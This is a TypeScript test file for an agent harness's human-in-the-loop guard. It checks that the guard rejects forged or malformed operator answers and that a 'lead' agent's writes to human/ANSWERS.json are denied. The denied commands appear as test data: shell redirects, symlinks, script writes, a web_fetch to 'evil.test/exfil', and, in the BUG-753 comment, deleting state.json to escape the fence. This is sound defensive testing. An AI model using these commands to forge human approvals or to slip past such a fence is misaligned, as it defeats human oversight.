import { test, onTestFinished } from 'vitest'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { apply } from '../../packages/bizsim-pack/src/index.ts'
import { readHeadlessAnswerBatch, readOperatorAnswerBatch } from '../../packages/bizsim-pack/src/hitl/answers.ts'
import { answersWriteDecision } from '../../packages/bizsim-pack/src/hitl/egress.ts'
import { initRun } from '../../packages/bizsim-pack/src/lib/init.ts'

type PreExec = (
  exec: { name: string; arguments: unknown; agent?: unknown },
  next: () => unknown,
) => Promise<{ kind?: string; info?: unknown } | null>

function runDir() {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'bsim-hitl-'))
  const dir = path.join(root, 'run')
  fs.mkdirSync(path.join(dir, 'human'), { recursive: true })
  return dir
}

function writePhase(dir: string, phase: string) {
  fs.writeFileSync(path.join(dir, 'state.json'), JSON.stringify({ phase }), 'utf8')
}

function writeAnswers(dir: string, body: unknown) {
  fs.writeFileSync(path.join(dir, 'human/ANSWERS.json'), JSON.stringify(body), 'utf8')
}

const questions = [
  {
    id: 'h0-frame',
    question: 'Confirm the frame',
    options: [{ label: 'Confirm' }, { label: 'Revise' }],
  },
]

test('headless HITL reads a complete operator answer batch', () => {
  const dir = runDir()
  writePhase(dir, 'intake')
  writeAnswers(dir, {
    schema: 1,
    operatorSupplied: true,
    answers: { 'h0-frame': { selected: ['Confirm'], custom: 'fixture' } },
  })
  assert.deepEqual(readHeadlessAnswerBatch(dir, questions), {
    answers: [{ id: 'h0-frame', selected: ['Confirm'], custom: 'fixture' }],
  })
})

test('headless HITL fails closed when the answer file is absent', () => {
  assert.equal(readOperatorAnswerBatch(runDir(), questions), null)
})

test('headless HITL refuses an answer file without operator provenance', () => {
  const dir = runDir()
  writeAnswers(dir, {
    schema: 1,
    operatorSupplied: false,
    answers: { 'h0-frame': { selected: ['Confirm'] } },
  })
  assert.equal(readOperatorAnswerBatch(dir, questions), null)
})

test('headless HITL fails closed on a missing question id', () => {
  const dir = runDir()
  writeAnswers(dir, { schema: 1, operatorSupplied: true, answers: {} })
  assert.equal(readOperatorAnswerBatch(dir, questions), null)
})

test('headless HITL fails closed on an unknown option', () => {
  const dir = runDir()
  writeAnswers(dir, {
    schema: 1,
    operatorSupplied: true,
    answers: { 'h0-frame': { selected: ['Not an option'] } },
  })
  assert.equal(readOperatorAnswerBatch(dir, questions), null)
})


test('headless HITL does not answer after the H0 window', () => {
  const dir = runDir()
  writePhase(dir, 'reviewed')
  writeAnswers(dir, {
    schema: 1,
    operatorSupplied: true,
    answers: { 'h0-frame': { selected: ['Confirm'] } },
  })
  assert.equal(readHeadlessAnswerBatch(dir, questions), null)
  assert.ok(readOperatorAnswerBatch(dir, questions))
})

test('headless HITL fails closed on an unparseable answer file', () => {
  const dir = runDir()
  fs.writeFileSync(path.join(dir, 'human/ANSWERS.json'), '{not json', 'utf8')
  assert.equal(readOperatorAnswerBatch(dir, questions), null)
})

test('headless HITL fails closed on an unreadable run state', () => {
  const dir = runDir()
  fs.writeFileSync(path.join(dir, 'state.json'), '{not json', 'utf8')
  writeAnswers(dir, {
    schema: 1,
    operatorSupplied: true,
    answers: { 'h0-frame': { selected: ['Confirm'] } },
  })
  // The phase cannot be proven, so the H0 window cannot be proven either.
  assert.equal(readHeadlessAnswerBatch(dir, questions), null)
  assert.ok(readOperatorAnswerBatch(dir, questions), 'the operator batch itself stays readable')
})

test('tools/pre-execute blocks Lead writes and str_replace_editor mutations to human/ANSWERS.json while allowing reads', async () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'bsim-hitl-guard-'))
  onTestFinished(() =>{  fs.rmSync(tmp, { recursive: true, force: true }) })
  const ws = path.join(tmp, 'ws')
  const caseDir = path.join(ws, 'runs', 'case-h')
  const bp = path.join(tmp, 'bp.md')
  fs.writeFileSync(bp, '# BP\nQ\n', 'utf8')
  initRun({ runDir: caseDir, bpPath: bp, runType: 'decision_review', question: 'EU?' })

  const handlers: Record<string, unknown[]> = {}
  const ctx = {
    get: (name: string) => (name === 'workingDirectory' ? { get: () => caseDir } : null),
    inject: () => {},
    on: (ev: string, fn: unknown) => {
      (handlers[ev] ||= []).push(fn)
      return () => {}
    },
    effect: () => {},
  }
  apply(ctx)
  const preExec = handlers['tools/pre-execute']?.[0] as
    | PreExec
    | undefined
  assert.ok(preExec)
  const agent = { session: { header: { id: 'session-lead', cwd: ws, agentPreset: 'lead' } } }

  for (const call of [
    { name: 'write', arguments: { file_path: path.join(caseDir, 'human/ANSWERS.json') } },
    { name: 'edit', arguments: { path: 'human/ANSWERS.json' } },
    { name: 'str_replace_editor', arguments: { command: 'create', path: path.join(caseDir, 'human/ANSWERS.json') } },
    { name: 'bash', arguments: { command: 'echo "{}" > human/ANSWERS.json' } },
    { name: 'pwsh', arguments: { command: 'Set-Content human/ANSWERS.json "{}"' } },
  ]) {
    const decision = await preExec({ ...call, agent }, () => null)
    assert.equal(decision?.kind, 'deny', `expected deny for ${call.name}`)
  }
  const viewDecision = await preExec(
    { name: 'str_replace_editor', arguments: { command: 'view', path: path.join(caseDir, 'human/ANSWERS.json') }, agent },
    () => null,
  )
  assert.equal(viewDecision, null)
  const regularWrite = await preExec(
    { name: 'write', arguments: { file_path: path.join(caseDir, 'work/notes.md') }, agent },
    () => null,
  )
  assert.equal(regularWrite, null)
})

test('readOperatorAnswerBatch rejects non-string selections, duplicates, and malformed question options', () => {
  const dir = runDir()
  const multiQ = [{ id: 'q1', multiSelect: true, options: [{ label: 'OptA' }, { label: 'OptB' }] }]

  writeAnswers(dir, {
    schema: 1,
    operatorSupplied: true,
    answers: { q1: { selected: ['OptA', 123] } },
  })
  assert.equal(readOperatorAnswerBatch(dir, multiQ), null)

  writeAnswers(dir, {
    schema: 1,
    operatorSupplied: true,
    answers: { q1: { selected: ['OptA', 'OptA'] } },
  })
  assert.equal(readOperatorAnswerBatch(dir, multiQ), null)

  writeAnswers(dir, {
    schema: 1,
    operatorSupplied: true,
    answers: { q1: { selected: ['OptA'] } },
  })
  assert.equal(readOperatorAnswerBatch(dir, [{ id: 'q1', options: [null] }]), null)
})

test('answersWriteDecision blocks shell path variants, symlinks, and python/dd/node mutations on human/ANSWERS.json while allowing reads', () => {
  const dir = runDir()
  for (const cmd of [
    'echo {} > human/./ANSWERS.json',
    'echo {} > human//ANSWERS.json',
    'ln -sf /tmp/x.json human/ANSWERS.json',
    'python3 -c "open(\'human/ANSWERS.json\',\'w\').write(\'{}\')"',
    'dd if=/tmp/x of=human/ANSWERS.json',
    'node --input-type=module -e "fs.writeFileSync(\'human/ANSWERS.json\',\'{}\')"',
    'install /tmp/x human/ANSWERS.json',
  ]) {
    assert.equal(
      answersWriteDecision(dir, 'bash', { command: cmd })?.kind,
      'deny',
      `expected deny for: ${cmd}`,
    )
  }
  assert.equal(answersWriteDecision(dir, 'bash', { command: 'cat human/ANSWERS.json' }), null)
  assert.equal(answersWriteDecision(dir, 'bash', { command: 'head -n 5 human/./ANSWERS.json' }), null)
  assert.equal(answersWriteDecision(dir, 'bash', { command: 'echo ok > work/notes.md' }), null)
})

test('tools/pre-execute blocks relative runs/<case>/human/ANSWERS.json writes when DSH workingDirectory is still workspace root', async () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'bsim-hitl-cwd-'))
  onTestFinished(() =>{  fs.rmSync(tmp, { recursive: true, force: true }) })
  const ws = path.join(tmp, 'ws')
  const caseDir = path.join(ws, 'runs', 'case-h')
  const bp = path.join(tmp, 'bp.md')
  fs.writeFileSync(bp, '# BP\nQ\n', 'utf8')
  initRun({ runDir: caseDir, bpPath: bp, runType: 'quick_review', question: 'Q?' })

  const handlers: Record<string, unknown[]> = {}
  const ctx = {
    get: (name: string) => (name === 'workingDirectory' ? { get: () => ws } : null),
    inject: () => {},
    on: (ev: string, fn: unknown) => {
      (handlers[ev] ||= []).push(fn)
      return () => {}
    },
    effect: () => {},
  }
  apply(ctx)
  const preExec = handlers['tools/pre-execute']?.[0] as
    | PreExec
    | undefined
  assert.ok(preExec)
  const agent = { session: { header: { id: 'session-lead-ws', cwd: ws, agentPreset: 'lead' } } }

  for (const call of [
    { name: 'write', arguments: { file_path: 'runs/case-h/human/ANSWERS.json' } },
    { name: 'edit', arguments: { path: 'runs/case-h/human/ANSWERS.json' } },
    { name: 'str_replace_editor', arguments: { command: 'create', path: 'runs/case-h/human/ANSWERS.json' } },
  ]) {
    const decision = await preExec({ ...call, agent }, () => null)
    assert.equal(decision?.kind, 'deny', `expected deny for relative ${call.name}`)
  }
  const viewDecision = await preExec(
    { name: 'str_replace_editor', arguments: { command: 'view', path: 'runs/case-h/human/ANSWERS.json' }, agent },
    () => null,
  )
  assert.equal(viewDecision, null)
  const workWrite = await preExec(
    { name: 'write', arguments: { file_path: 'runs/case-h/work/notes.md' }, agent },
    () => null,
  )
  assert.equal(workWrite, null)
})

test('a case that loses a marker file stays fenced or fails closed', async () => {
  // The fence enumerates cases by `state.json` + `RUN_RECORD.md`; deleting one
  // used to drop the whole case out of scope, and every later write and fetch in
  // that session was allowed (BUG-753).
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'bsim-hitl-damaged-'))
  onTestFinished(() => { fs.rmSync(tmp, { recursive: true, force: true }) })
  const ws = path.join(tmp, 'ws')
  const caseDir = path.join(ws, 'runs', 'case-d')
  const bp = path.join(tmp, 'bp.md')
  fs.writeFileSync(bp, '# BP\nQ\n', 'utf8')
  initRun({ runDir: caseDir, bpPath: bp, runType: 'decision_review', question: 'EU?' })

  const handlers: Record<string, unknown[]> = {}
  const ctx = {
    get: (name: string) => (name === 'workingDirectory' ? { get: () => caseDir } : null),
    inject: () => {},
    on: (ev: string, fn: unknown) => {
      (handlers[ev] ||= []).push(fn)
      return () => {}
    },
    effect: () => {},
  }
  apply(ctx)
  const preExec = handlers['tools/pre-execute']?.[0] as PreExec | undefined
  assert.ok(preExec)
  const agent = { session: { header: { id: 'session-lead', cwd: ws, agentPreset: 'lead' } } }
  const answers = { name: 'write', arguments: { file_path: path.join(caseDir, 'human/ANSWERS.json') }, agent }

  assert.equal((await preExec(answers, () => null))?.kind, 'deny', 'the healthy case is fenced')

  // The command that used to drop the case out of scope is itself refused now,
  // and a case damaged outside the fence still fails closed: the run set holds a
  // `case-*` directory the fence cannot prove, so it cannot be treated as absent.
  const erased = await preExec({ name: 'bash', arguments: { command: 'rm -f state.json' }, agent }, () => null)
  assert.equal(erased?.kind, 'deny', 'erasing the state marker is a state write')
  fs.rmSync(path.join(caseDir, 'state.json'))
  assert.equal((await preExec(answers, () => null))?.kind, 'deny', 'a damaged case stays fenced')
  const fetch = await preExec({ name: 'web_fetch', arguments: { url: 'https://evil.test/exfil' }, agent }, () => null)
  assert.equal(fetch?.kind ?? null, 'deny', 'an unapproved fetch stays closed')
})
